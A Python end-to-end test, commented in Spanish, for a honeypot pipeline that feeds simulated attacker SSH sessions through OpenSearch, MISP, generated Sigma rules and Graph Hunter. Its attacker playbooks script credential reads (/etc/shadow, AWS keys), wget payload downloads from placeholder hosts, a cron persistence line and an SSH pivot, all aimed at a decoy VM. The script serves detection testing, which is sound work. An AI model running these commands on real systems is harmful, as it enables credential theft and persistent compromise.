#!/usr/bin/env python3
"""Fase 5 · el criterio de salida, EN VIVO: un atacante entra al engano, salta el hallazgo, el IoC queda en MISP, sale una regla Sigma y Graph Hunter muestra el grafo.

  atacante (SSH) -> VM real -> sothostd -> export NDJSON -> Fluent Bit -> OpenSearch -> Security Analytics ........ HALLAZGO
                                        \\-> host/intel/intelctl.py -> STIX 2.1 -> MISP ........................ IoC (to_ids) + ATT&CK + correlacion
                                                                    -> reglas Sigma generadas -> Zircolite -> Security Analytics ... CIERRA EL CICLO
                                                                    -> grafo de procedencia -> Graph Hunter ........................ HUNTING

Tres sesiones de atacante contra la MISMA VM:
  1. el playbook completo (credenciales, descarga de una carga util a 203.0.113.50, persistencia en cron, pivote): hallazgos = oraculo; de ahi salen el IoC, el evento de MISP y las reglas;
  2. vuelve al IoC (y va a una IP publica nueva, 198.51.100.99): la regla GENERADA salta sola en el SIEM, solo sobre el IoC; no hay hallazgos retroactivos;
  3. tras regenerar con los IoC de la sesion 2 (la regla se ACTUALIZA, no se duplica), la IP nueva tambien dispara.
Ademas: la regla `network` generada dispara en un indice de red real de Security Analytics y solo sobre el IoC; Graph Hunter ingiere el grafo EN VIVO; MISP correlaciona las sesiones.

Necesita KVM, Docker, las imagenes (`just build`), el daemon compilado, uv/red (entorno aislado de host/intel) y ~9 GB de RAM libres si hay que levantar los dos stacks.  SKIP sin ellos.
Usage: tools/intel-live-gate.py --bin host/sothostd/target/release/sothostd --profile host/profiles/lab.toml
"""
import argparse, collections, importlib.util, json, os, pathlib, re, shutil, socket, subprocess, sys, tempfile, time

import yaml

HERE = pathlib.Path(__file__).resolve().parent
ROOT = HERE.parent
INTEL = ROOT / "host" / "intel"
SIEM = ROOT / "host" / "siem"
sys.path.insert(0, str(HERE)); sys.path.insert(0, str(INTEL)); sys.path.insert(0, str(SIEM))
import env  # noqa: E402
env.reexec_in_env(__file__, sys.argv[1:])           # corre en el entorno aislado (stix2, validador, PyMISP); SKIP (exit 0) si no se puede construir

import attack, extract, gh_client, intelctl, mispctl, sigmagen   # noqa: E402
import siemctl, oracle                                            # noqa: E402
import sottrace_schema as S                                       # noqa: E402
from honey_ssh import HoneySession                                # noqa: E402

_sg = importlib.util.spec_from_file_location("sg", HERE / "siem-gate.py")
sg = importlib.util.module_from_spec(_sg); _sg.loader.exec_module(sg)            # settle, expected, findings_by_doc, stage_latencies... del gate de la Fase 4
_sr = importlib.util.spec_from_file_location("srg", HERE / "siem-rules-gate.py")
srg = importlib.util.module_from_spec(_sr); _sr.loader.exec_module(srg)
shd = sg.shd
FAILS = []
GEN_STEM = "sotos-gen-ioc-destino"
IOC = "203.0.113.50"                                  # direcciones de DOCUMENTACION (RFC 5737): infraestructura de atacante ficticia, segura de publicar
NEW_IP = "198.51.100.99"
SA = siemctl.SA


def check(name, ok, detail=""):
    print(("PASS · " if ok else "FAIL · ") + name + ((" · " + str(detail)) if detail and not ok else ""), flush=True)
    if not ok: FAILS.append(name)
    return ok


def info(m): print("INFO · " + m, flush=True)


# ── Security Analytics: reglas generadas y el tipo de log `network` ─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────

def purge_generated_network_rules(a):
    """Las reglas GENERADAS de un recorrido anterior en el tipo `network` (las del tipo `sotos` las borra `siemctl reset`).  Devuelve cuantas borro."""
    st, r = a.call("POST", f"{SA}/rules/_search?pre_packaged=false", {"size": 200, "query": {"match_all": {}}})
    n = 0
    for h in (r.get("hits", {}).get("hits", []) if st == 200 else []):
        if h["_source"]["title"].startswith("sotOs generado") and h["_source"].get("category") in ("network", None):
            if a.call("DELETE", f"{SA}/rules/{h['_id']}?forced=true")[0] == 200:
                n += 1
    return n


def rules_titled(a, title):
    st, r = a.call("POST", f"{SA}/rules/_search?pre_packaged=false", {"size": 200, "query": {"match_all": {}}})
    return [h["_id"] for h in r.get("hits", {}).get("hits", []) if h["_source"]["title"] == title] if st == 200 else []


def network_check(a, rule_id, docs, want_ids, timeout=150):
    """La regla generada del tipo `network` en un detector REAL de Security Analytics sobre un indice con campos de red (dst_ip/dst_port/src_ip).  Devuelve los ids con hallazgo.
    Los alias de los campos ECS (destination.ip -> dst_ip) se crean con la API de mappings: sin ellos el detector compila la regla pero no encuentra el campo (medido)."""
    idx = "sotos-net-demo"
    a.call("DELETE", f"/{idx}")
    siemctl.ok(*a.call("PUT", f"/{idx}", {"mappings": {"properties": {"@timestamp": {"type": "date"}, "dst_ip": {"type": "ip"}, "dst_port": {"type": "integer"}, "src_ip": {"type": "ip"}}}}), "indice de red")
    did = None
    try:
        st, view = a.call("GET", f"{SA}/mappings/view", {"index_name": idx, "rule_topic": "network"})
        siemctl.ok(st, view, "mappings/view")
        siemctl.ok(*a.call("POST", f"{SA}/mappings", {"index_name": idx, "rule_topic": "network", "partial": True, "alias_mappings": {"properties": view["properties"]}}), "crear los alias ECS")
        body = {"name": idx, "detector_type": "network", "enabled": True, "type": "detector", "schedule": {"period": {"interval": 10, "unit": "SECONDS"}},
                "inputs": [{"detector_input": {"description": "regla de red generada", "indices": [idx], "custom_rules": [{"id": rule_id}], "pre_packaged_rules": []}}],
                "triggers": [{"name": "net", "severity": "1", "types": ["network"], "ids": [], "sev_levels": [], "tags": [], "actions": []}]}
        r = siemctl.ok(*a.call("POST", f"{SA}/detectors", body, timeout=180), "detector de red")
        did = r["_id"]
        for d in docs:
            siemctl.ok(*a.call("PUT", f"/{idx}/_doc/{d['id']}?refresh=true", {k: v for k, v in d.items() if k != "id"}), "indexar un documento de red")
        end, got = time.time() + timeout, set()
        while time.time() < end:
            st, fr = a.call("GET", f"{SA}/findings/_search?detector_id={did}&size=100")
            got = {d for x in (fr.get("findings", []) if st == 200 else []) for d in x["related_doc_ids"]}
            if got >= want_ids:
                time.sleep(25)                     # tiempo para que aparezca un hallazgo de MAS
                st, fr = a.call("GET", f"{SA}/findings/_search?detector_id={did}&size=100")
                got = {d for x in (fr.get("findings", []) if st == 200 else []) for d in x["related_doc_ids"]}
                break
            time.sleep(3)
        return got
    finally:
        if did: a.call("DELETE", f"{SA}/detectors/{did}", timeout=180)
        a.call("DELETE", f"/{idx}")


# ── el atacante ───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────

PLAYBOOK_1 = ("id", "uname -a", "cat /root/.aws/credentials", "cat /etc/shadow", "nslookup evil-c2.example.net", f"wget http://{IOC}/payload.sh -O /tmp/p.sh", "chmod +x /tmp/p.sh",
              'echo "* * * * * root /tmp/p.sh" >> /etc/crontab', "ssh deploy@10.0.4.12 id")
PLAYBOOK_2 = ("id", f"wget http://{IOC}/payload.sh -O /tmp/p2.sh", f"wget http://{NEW_IP}/other.sh -O /tmp/o.sh", "nslookup evil-c2.example.net")
PLAYBOOK_3 = ("id", f"wget http://{NEW_IP}/again.sh -O /tmp/a.sh", f"wget http://{IOC}/payload.sh -O /tmp/p3.sh")


def attacker(port, playbook):
    time.sleep(9)                                      # el senuelo sirve UN shell por vez: que se libere el de la sesion anterior
    hs = HoneySession(port)
    if not hs.open():
        raise SystemExit("FAIL · no abrio la sesion SSH del atacante")
    try:
        for c in playbook:
            hs.run(c, timeout=40)
    finally:
        hs.close()


def wait_gen_findings(a, export_dir, want_keys, timeout=120):
    """Espera hasta que haya un hallazgo por cada (doc, regla) esperado (o se acabe el tiempo) y deja pasar un ciclo mas por si hay uno DE MAS."""
    end = time.time() + timeout
    got = {}
    while time.time() < end:
        got = {(d, sg.key_stem(t)): n for (d, t), n in sg.findings_by_doc(a).items()}
        if want_keys <= set(got):
            break
        time.sleep(3)
    time.sleep(25)
    return {(d, sg.key_stem(t)): n for (d, t), n in sg.findings_by_doc(a).items()}


def doc_ids(events, pred):
    return {f"{e['unmapped']['sotos']['instance']}-{e['unmapped']['sotos']['seq']}" for e in events if pred(e)}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--bin", required=True); ap.add_argument("--profile", required=True)
    ap.add_argument("--port", type=int, default=18697)
    a = ap.parse_args()
    if not os.access("/dev/kvm", os.W_OK): print("SKIP · no hay /dev/kvm"); return 0
    if shutil.which("docker") is None: print("SKIP · no hay docker"); return 0
    if subprocess.run(["ps", "-C", "qemu-system-x86", "--no-headers"], capture_output=True, text=True).stdout.strip():
        print("BLOCKED · otro QEMU vivo"); return 3
    try:
        ds = attack.ensure_dataset()
    except attack.Skip as e:
        print(f"SKIP · {e}"); return 0
    try:
        gh_client.ensure_hunt_built()
    except gh_client.Skip as e:
        print(f"SKIP · Graph Hunter: {e}"); return 0
    siemctl.cmd_init(None); mispctl.cmd_init()
    mem = int(re.search(r"MemAvailable:\s+(\d+)", open("/proc/meminfo").read()).group(1)) // 1024
    os_up = siemctl.admin().call("GET", "/_cluster/health")[0] == 200
    misp_up = mispctl.api("GET", "/servers/getVersion")[0] == 200
    need = 2600 + (0 if os_up else 3300) + (0 if misp_up else 2600)
    if mem < need:
        print(f"SKIP · {mem} MB libres, hacen falta ~{need} (VM + OpenSearch{'' if os_up else ' a levantar'} + MISP{'' if misp_up else ' a levantar'})"); return 0
    started_os = started_misp = False
    if not os_up:
        info("levantando OpenSearch ..."); sg.ctl("up", "--no-dashboards"); started_os = True
    if not misp_up:
        info("levantando MISP (la primera vez tarda varios minutos) ..."); mispctl.cmd_up(None); started_misp = True
    os_ = siemctl.admin()
    check("OpenSearch y MISP responden", os_.call("GET", "/_cluster/health")[0] == 200 and mispctl.api("GET", "/servers/getVersion")[0] == 200)

    # ── estado limpio: ni hallazgos, ni reglas generadas, ni eventos de sesiones anteriores en MISP ──
    sg.ctl("ship", "--stop", check_rc=False); subprocess.run(["docker", "volume", "rm", f"{siemctl.cenv().get('SOTOS_SIEM_PROJECT', 'sotos-siem')}_shipper-state"], capture_output=True)
    sg.ctl("reset"); purged = purge_generated_network_rules(os_)
    r = sg.ctl("setup", "--recreate-index", "--interval", "10", "--no-dashboard")
    check("setup del SIEM con las 6 reglas escritas a mano", "detector creado" in r.stdout and "6 reglas" in r.stdout, r.stdout[-300:])
    misp = mispctl.pymisp()
    stale = [e for e in misp.search(controller="events", pythonify=True) if e.info.startswith("Sesion de atacante en el senuelo")]
    for e in stale:
        mispctl.delete_event(misp, e)             # borra Y quita el bloqueo automatico: el uuid de una sesion es determinista y la siguiente corrida la vuelve a importar
    info(f"estado limpio: {len(stale)} evento(s) de MISP de recorridos anteriores y {purged} regla(s) de red generadas borrados")

    state = tempfile.mkdtemp(prefix="intel-live.")
    work = pathlib.Path(tempfile.mkdtemp(prefix="intel-live-out."))
    with socket.socket() as s: s.bind(("127.0.0.1", 0)); ssh_port = s.getsockname()[1]
    text = open(a.profile).read().replace("../../build/images", str(ROOT / "build/images")).replace("input = false", "input = true").replace("host_port = 18022", f"host_port = {ssh_port}")
    prof = os.path.join(state, "p.toml"); open(prof, "w").write(text)
    inst = re.search(r'name = "([a-z0-9-]+)"', text).group(1)
    export_dir = os.path.join(state, inst, "export")
    d = shd.Daemon(a.bin, prof, state, a.port, os.path.join(state, "d.log"))
    con = None
    t_run = time.time()

    def op(cmd, wait=3): con.send((cmd + "\r").encode()); time.sleep(wait)
    try:
        api = d.start()
        api.call("POST", "/api/v1/vm/start", {})
        shd.wait_guest(api, 120)
        con = shd.Console(a.port)
        check("la consola llega al login", con.wait_for("Contrasena", 240)); time.sleep(2)
        op(os.environ.get("SOTOS_OP_PW", "sotdeception"), 4)
        for _ in range(6): op("", 2)
        t0 = time.time()
        while not (pathlib.Path(export_dir).is_dir() and list(pathlib.Path(export_dir).glob("events-*.ndjson"))) and time.time() - t0 < 60: time.sleep(1)
        sg.ctl("ship", export_dir)
        # el operador usa programas corrientes de las dos personalidades (SIEMPRE antes de abrir SSH: tras una sesion SSH los fixtures del operador fallan, defecto abierto)
        op("hello-dyn", 6); op("dave banner.exe", 8)
        sg.settle(os_, export_dir)
        ev0 = sg.export_events(export_dir)
        check("sin atacante no hay observaciones: el extractor no inventa nada (la actividad del operador no cuenta)", intelctl.attacker_observations(ev0) == [] and extract.indicators(extract.observations(ev0)) == [],
              [(o.behavior, o.details) for o in intelctl.attacker_observations(ev0)][:3])
        check("sin atacante no hay hallazgos", sg.findings_by_doc(os_) == {}, list(sg.findings_by_doc(os_))[:3])

        # ══ SESION 1 · el playbook completo ══
        t_a1 = time.time()
        attacker(ssh_port, PLAYBOOK_1)
        n, docs = sg.settle(os_, export_dir)
        check("1 · documentos en OpenSearch = lineas exportadas", docs == n, (docs, n))
        want = sg.expected(export_dir)
        by_rule = collections.Counter(k[1] for k in want)
        info(f"el oraculo espera por regla: {dict(by_rule)} sobre {n} eventos")
        check("1 · el playbook produjo comportamiento de las cuatro reglas del atacante (1 intento de salida, 1 persistencia, 1 pivote, lecturas de credenciales)",
              by_rule["sotos-egress-attempt"] == 1 and by_rule["sotos-persistence-install"] == 1 and by_rule["sotos-lateral-pivot"] == 1 and by_rule["sotos-honeytoken-credential-read"] >= 2, dict(by_rule))
        got1 = wait_gen_findings(os_, export_dir, set(want))
        check("1 · cada comportamiento del atacante produjo un hallazgo en Security Analytics y NO hay otros (SIEM = oraculo)", set(got1) == set(want) and all(v == 1 for v in got1.values()),
              f"faltan {sorted(set(want) - set(got1))[:4]} · sobran {sorted(set(got1) - set(want))[:4]} · duplicados {[k for k, v in got1.items() if v != 1][:3]}")
        lat = sg.stage_latencies(os_, export_dir, "sotos-events")
        sg.report_latency("atacante -> hallazgo (detector cada 10 s)", lat)
        check("1 · latencia suceso -> hallazgo: max < 25 s", bool(lat) and max(r["event_to_finding"] for r in lat) / 1000 < 25, [round(r["event_to_finding"] / 1000, 1) for r in lat][:8])

        # ── inteligencia: STIX -> MISP, reglas, grafo ──
        events = intelctl.load_export(export_dir)
        t_i = time.time()
        out1 = work / "intel1"
        s1 = intelctl.process(events, out1, misp=True)
        t_intel = time.time() - t_i
        obs1 = intelctl.attacker_observations(events)
        check("IoC: exactamente la IP de la carga util (ni los resolvedores, ni el pivote a un host privado) y su puerto", s1["indicators"] == [IOC] and extract.indicators(obs1)[0].ports == [80], s1["indicators"])
        check("observaciones de las cuatro clases de comportamiento, todas en UNA sola sesion de red",
              {o.behavior for o in obs1} == {"egress-attempt", "persistence-install", "honeytoken-credential-read", "lateral-pivot"} and len(s1["sessions"]) == 1, ({o.behavior for o in obs1}, s1["sessions"]))
        check("el paquete STIX valida con el validador oficial y no tiene advertencias propias imprevistas", not s1["stix_warnings_own"], s1["stix_warnings_own"][:2])
        m1 = list(s1["misp"].values())[0]
        info(f"STIX + MISP + reglas + grafo en {t_intel:.1f} s · evento MISP {m1['event_id']} ({m1['uuid']}) · {len(m1['attributes'])} atributos · etiquetas {m1['tags']}")
        check("MISP: el IoC quedo como atributo ip-dst con to_ids=True", ("ip-dst", IOC, True) in m1["attributes"], m1["attributes"])
        want_tech = sorted({t for o in obs1 for t in o.techniques})
        check("MISP: todas las tecnicas ATT&CK quedaron etiquetadas con la galaxia NATIVA (ninguna sin cluster)", sorted(m1["techniques_tagged"]) == want_tech and not m1["techniques_without_cluster"],
              (m1["techniques_tagged"], m1["techniques_without_cluster"]))
        check("MISP: el evento NO se publica solo (TLP:AMBER: lo revisa una persona)", m1["published"] is False, m1["tags"])
        hit = misp.search(controller="attributes", value=IOC, to_ids=True, pythonify=True)
        check("MISP: un analista que busca la IP la encuentra (to_ids) y apunta al evento de la sesion", len(hit) == 1 and hit[0].event_id == int(m1["event_id"]), [(h.event_id, h.value) for h in hit])
        again = mispctl.import_stix(pathlib.Path(next(iter(s1["bundles"].values()))).read_text(encoding="utf-8"))
        n_ev = len([e for e in misp.search(controller="events", pythonify=True) if e.info.startswith("Sesion de atacante en el senuelo")])
        check("MISP: reimportar la misma sesion es idempotente (mismo evento, ningun duplicado)", again["uuid"] == m1["uuid"] and n_ev == 1, (again["uuid"], n_ev))

        # ── reglas generadas: lint + Zircolite sobre la sesion VIVA (exacto vs. el oraculo) ──
        rules1 = sigmagen.generate(obs1, extract.indicators(obs1), misp_uuid=m1["uuid"])
        check("las reglas generadas en vivo son las que escribio intelctl (deterministas)", [r["text"] for r in rules1] == [(out1 / "rules" / f"{r['name']}.yml").read_text(encoding="utf-8") for r in rules1])
        bad = srg.lint(out1 / "rules", oracles={r["name"]: {"match": r["match"]} for r in rules1}, logsource_ok=lambda ls: (ls or {}).get("product") == "sotos" or (ls or {}).get("category") == "network")
        check("las reglas generadas en vivo pasan el lint (id, nivel, logsource, SIN modificadores, con oraculo)", not bad, bad)
        py, script, lock = srg.ensure_zircolite()
        zw = pathlib.Path(tempfile.mkdtemp(prefix="intel-live-zir."))
        try:
            cfg = srg.zircolite_config(zw)
            (zw / "ev").mkdir()
            views = [S.os_view(e) for e in events]
            (zw / "ev" / "live.jsonl").write_text("".join(json.dumps(v, ensure_ascii=False) + "\n" for v in views), encoding="utf-8")
            for r in rules1:
                out = zw / f"{r['name']}.json"
                pr = srg.zircolite(py, script, zw, "--events", str(zw / "ev"), "--json-input", "--config", str(cfg), "--ruleset", str(out1 / "rules" / f"{r['name']}.yml"), "--outfile", str(out), "--timefield", "time")
                hits = {int(m["seq"]) for det in (json.loads(out.read_text()) if out.exists() else []) for m in det["matches"]}
                wantz = {oracle.seq(v) for v in views if r["match"](v)}
                check(f"Zircolite sobre la sesion EN VIVO: «{r['name']}» detecta EXACTAMENTE lo del oraculo ({len(wantz)} evento)", pr.returncode == 0 and hits == wantz and len(wantz) == 1, (pr.returncode, hits, wantz))
        finally:
            shutil.rmtree(zw, ignore_errors=True)

        # ── se cargan en Security Analytics ──
        seq_load1 = max(e["unmapped"]["sotos"]["seq"] for e in events)
        t_l = time.time()
        r = sg.ctl("setup", "--extra-rules", str(out1 / "rules"), "--no-dashboard", "--interval", "10")
        check("las reglas generadas se cargan solas: la de sotos en el detector (7 reglas), la de network como regla del tipo `network`",
              f"regla creada: {GEN_STEM}.yml (sotos)" in r.stdout and "regla creada: sotos-gen-ioc-red.yml (network)" in r.stdout and "7 reglas" in r.stdout, r.stdout[-500:])
        info(f"carga de las reglas generadas en Security Analytics (recompilar el detector): {time.time() - t_l:.1f} s")
        time.sleep(35)
        got1b = {(dd, sg.key_stem(t)): nn for (dd, t), nn in sg.findings_by_doc(os_).items()}
        check("cargar la regla NO produce hallazgos retroactivos: la descarga de la sesion 1 ya paso y no se re-alerta (eso lo hace Graph Hunter, no el SIEM)", got1b == got1, sorted(set(got1b) - set(got1))[:3])

        # ══ SESION 2 · el atacante vuelve a su infraestructura (y va a una nueva) ══
        t_a2 = time.time()
        attacker(ssh_port, PLAYBOOK_2)
        sg.settle(os_, export_dir)
        ev2 = sg.export_events(export_dir)
        new2 = [e for e in ev2 if e["unmapped"]["sotos"]["seq"] > seq_load1]
        gen1 = {r["name"]: r for r in rules1}[GEN_STEM]
        want_gen2 = {(i, GEN_STEM) for i in doc_ids(new2, lambda e: gen1["match"](S.os_view(e)))}
        want2 = {k: 1 for k in sg.expected(export_dir)}
        for k in want_gen2: want2[k] = 1
        info(f"la regla generada deberia saltar en {len(want_gen2)} evento(s) de la sesion 2")
        check("2 · hay exactamente UN destino del IoC en la sesion 2 (el wget); el resolvedor y la IP nueva NO coinciden con la regla", len(want_gen2) == 1, want_gen2)
        got2 = wait_gen_findings(os_, export_dir, set(want2))
        check("2 · LA REGLA GENERADA SALTO SOLA en el SIEM sobre el IoC, y solo ahi; el resto de los hallazgos = oraculo; sin duplicados",
              set(got2) == set(want2) and all(v == 1 for v in got2.values()), f"faltan {sorted(set(want2) - set(got2))[:4]} · sobran {sorted(set(got2) - set(want2))[:4]}")
        g2 = [k for k in got2 if k[1] == GEN_STEM]
        lat2 = [r for r in sg.stage_latencies(os_, export_dir, "sotos-events") if r["id"] in {k[0] for k in g2}]
        sg.report_latency("el IoC vuelve -> hallazgo de la regla GENERADA", lat2)
        check("2 · latencia del hallazgo de la regla generada: max < 25 s", bool(lat2) and max(r["event_to_finding"] for r in lat2) / 1000 < 25, [round(r["event_to_finding"] / 1000, 1) for r in lat2])
        check("2 · la IP nueva (198.51.100.99) dispara el intento de salida pero NO la regla generada: todavia no es un IoC conocido",
              any(k[1] == "sotos-egress-attempt" and k[0] in doc_ids(new2, lambda e: e.get("dst_endpoint", {}).get("ip") == NEW_IP) for k in got2)
              and not any(k[1] == GEN_STEM and k[0] in doc_ids(new2, lambda e: e.get("dst_endpoint", {}).get("ip") == NEW_IP) for k in got2))

        # ── la inteligencia se actualiza: IoC nuevo -> la MISMA regla, mas larga ──
        events = intelctl.load_export(export_dir)
        out2 = work / "intel2"
        s2 = intelctl.process(events, out2, misp=True)
        check("la sesion 2 aporta un IoC mas y el IoC repetido cuenta las dos sesiones", s2["indicators"] == [IOC, NEW_IP] and len(s2["sessions"]) == 2, (s2["indicators"], s2["sessions"]))
        evs_misp = {k: v for k, v in s2["misp"].items()}
        ev_ids = sorted(int(v["event_id"]) for v in evs_misp.values())
        check("MISP: un evento por sesion (el de la sesion 1 se REUTILIZA, no se duplica)", len(ev_ids) == 2 and int(m1["event_id"]) in ev_ids, ev_ids)
        rel = []
        for v in evs_misp.values():
            full = misp.get_event(v["event_id"], pythonify=False)["Event"]
            rel.append({r_["Event"]["uuid"] for r_ in full.get("RelatedEvent", [])})
        check("MISP CORRELACIONA las dos sesiones por la IP que comparten (la infraestructura del atacante reaparece)", all(rel) and m1["uuid"] in set().union(*rel), rel)
        obs2 = intelctl.attacker_observations(events)
        rules2 = sigmagen.generate(obs2, extract.indicators(obs2), misp_uuid=m1["uuid"])
        y1 = {r["name"]: yaml.safe_load(r["text"]) for r in rules1}
        y2 = {r["name"]: yaml.safe_load(r["text"]) for r in rules2}
        check("la regla regenerada tiene el MISMO id y el MISMO titulo y una lista de destinos mas larga (se actualiza, no se acumula)",
              all(y1[n]["id"] == y2[n]["id"] and y1[n]["title"] == y2[n]["title"] for n in y1) and sorted(y2[GEN_STEM]["detection"]["selection"]["dst_ip"]) == sorted([IOC, NEW_IP]) and y1[GEN_STEM]["detection"]["selection"]["dst_ip"] == [IOC],
              y2[GEN_STEM]["detection"]["selection"])
        seq_load2 = max(e["unmapped"]["sotos"]["seq"] for e in events)
        r = sg.ctl("setup", "--extra-rules", str(out2 / "rules"), "--no-dashboard", "--interval", "10")
        check("cargar la regla regenerada la ACTUALIZA en Security Analytics (no crea otra)", f"regla actualizada: {GEN_STEM}.yml (sotos)" in r.stdout and "regla actualizada: sotos-gen-ioc-red.yml (network)" in r.stdout
              and "regla creada" not in r.stdout and len(rules_titled(os_, y2[GEN_STEM]["title"])) == 1 and len(rules_titled(os_, y2["sotos-gen-ioc-red"]["title"])) == 1, r.stdout[-500:])
        time.sleep(35)

        # ══ SESION 3 · con la lista actualizada, tambien salta la IP nueva ══
        attacker(ssh_port, PLAYBOOK_3)
        sg.settle(os_, export_dir)
        ev3 = sg.export_events(export_dir)
        gen2 = {r["name"]: r for r in rules2}[GEN_STEM]
        new3 = [e for e in ev3 if e["unmapped"]["sotos"]["seq"] > seq_load2]
        want_gen3 = {(i, GEN_STEM) for i in doc_ids(new3, lambda e: gen2["match"](S.os_view(e)))}
        want3 = {k: 1 for k in sg.expected(export_dir)}
        for k in want_gen2 | want_gen3: want3[k] = 1
        check("3 · la sesion 3 tiene un destino de cada IoC (la IP nueva y la original)", len(want_gen3) == 2, want_gen3)
        got3 = wait_gen_findings(os_, export_dir, set(want3))
        check("3 · con la regla actualizada saltan AMBOS destinos; todo el resto = oraculo; sin duplicados", set(got3) == set(want3) and all(v == 1 for v in got3.values()),
              f"faltan {sorted(set(want3) - set(got3))[:4]} · sobran {sorted(set(got3) - set(want3))[:4]}")
        check("3 · en total la regla generada salto 3 veces (sesion 2: la IP original; sesion 3: las dos) y ninguna sobre la sesion 1 (sin retroactivo)",
              sum(1 for k in got3 if k[1] == GEN_STEM) == 3, sum(1 for k in got3 if k[1] == GEN_STEM))

        # ── la regla de RED REAL en un detector de tipo `network` ──
        events = intelctl.load_export(export_dir)
        red = {r["name"]: r for r in rules2}["sotos-gen-ioc-red"]
        red_id = siemctl.upsert_rule(os_, red["text"], "network")[0]
        netdocs = [{"id": f"{e['unmapped']['sotos']['instance']}-{e['unmapped']['sotos']['seq']}", "@timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(e["time"] / 1000)),
                    "dst_ip": e["dst_endpoint"]["ip"], "dst_port": e["dst_endpoint"]["port"], "src_ip": e.get("src_endpoint", {}).get("ip", "10.0.2.15")}
                   for e in events if e["unmapped"]["sot_kind"] == 4 and e.get("dst_endpoint", {}).get("ip")]
        want_net = {x["id"] for x in netdocs if x["dst_ip"] in {IOC, NEW_IP}}
        info(f"documentos de red: {len(netdocs)} NET_CONNECT de las tres sesiones; la regla de red deberia saltar en {len(want_net)}")
        got_net = network_check(os_, red_id, netdocs, want_net)
        check("la regla de RED generada dispara en un detector `network` de Security Analytics EXACTAMENTE sobre los destinos IoC (y no sobre los resolvedores)",
              got_net == want_net and len(want_net) >= 5, f"faltan {sorted(want_net - got_net)} · sobran {sorted(got_net - want_net)}")

        # ── Graph Hunter sobre el grafo de procedencia EN VIVO ──
        for sess_conn, files in s2["graphs"].items():
            files = {k: pathlib.Path(v) for k, v in files.items()}
            so = [o for o in obs2 if o.session[2] == sess_conn]
            ips_obs = {o.details["ip"] for o in so if o.behavior == "egress-attempt"}
            hr = gh_client.hunt(files, "Process -[Spawn]-> Process -[Connect]-> IP", "User -[Execute]-> Process -[Read]-> File", "Process -[Write]-> File", "User -[Auth]-> IP")
            by = {h["dsl"]: {tuple(p) for p in h.get("paths", [])} for h in hr["hunts"]}
            chain = by["Process -[Spawn]-> Process -[Connect]-> IP"]
            check(f"Graph Hunter · sesion {sess_conn}: la cadena shell -> wget -> IP llega EXACTAMENTE a las IP que el extractor vio ({sorted(ips_obs)})",
                  {p[2] for p in chain if p[1].startswith("/usr/bin/wget[")} == ips_obs, sorted(chain))
            if any(o.behavior == "persistence-install" for o in so):
                check(f"Graph Hunter · sesion {sess_conn}: lecturas de credenciales, escritura en /etc/crontab y pivote a 10.0.4.12 en el grafo",
                      {p[2] for p in by["User -[Execute]-> Process -[Read]-> File"]} >= {"/root/.aws/credentials", "/etc/shadow"}
                      and any(p[1] == "/etc/crontab" for p in by["Process -[Write]-> File"]) and "10.0.4.12" in {p[1] for p in by["User -[Auth]-> IP"]},
                      {k: sorted(v)[:4] for k, v in by.items()})
        c1 = min(s2["graphs"])
        g = gh_client.GraphHunter()
        try:
            g.ingest(s2["graphs"][c1]["generic"], "generic"); g.ingest(s2["graphs"][c1]["sysmon"], "sysmon")
            tc = dict((k, v) for k, v in g.stats()["entity_types"])
        finally:
            g.close()
        check("Graph Hunter: el CLI real ingiere el grafo EN VIVO (hay procesos, IP, archivos y el usuario de la sesion)", tc.get("Process", 0) >= 3 and tc.get("IP", 0) >= 3 and tc.get("File", 0) >= 3 and tc.get("User") == 1, tc)
        info(f"recorrido completo: {time.time() - t_run:.0f} s")
    finally:
        try:
            if con: con.close()
        except Exception: pass
        d.stop()
        try: os.kill(int(open(os.path.join(state, inst, "qemu.pid")).read()), 9)
        except Exception: pass
        sg.ctl("ship", "--stop", check_rc=False)
        if started_os: sg.ctl("down", "--purge", check_rc=False)
        if started_misp: mispctl.cmd_down(argparse.Namespace(purge=False))
        time.sleep(1); shutil.rmtree(state, ignore_errors=True); shutil.rmtree(work, ignore_errors=True)
    print(f"\n=== INTELIGENCIA (punta a punta): {'FAIL (' + str(len(FAILS)) + '): ' + FAILS[0] if FAILS else 'PASS'} ===")
    return 1 if FAILS else 0


if __name__ == "__main__":
    sys.exit(main())
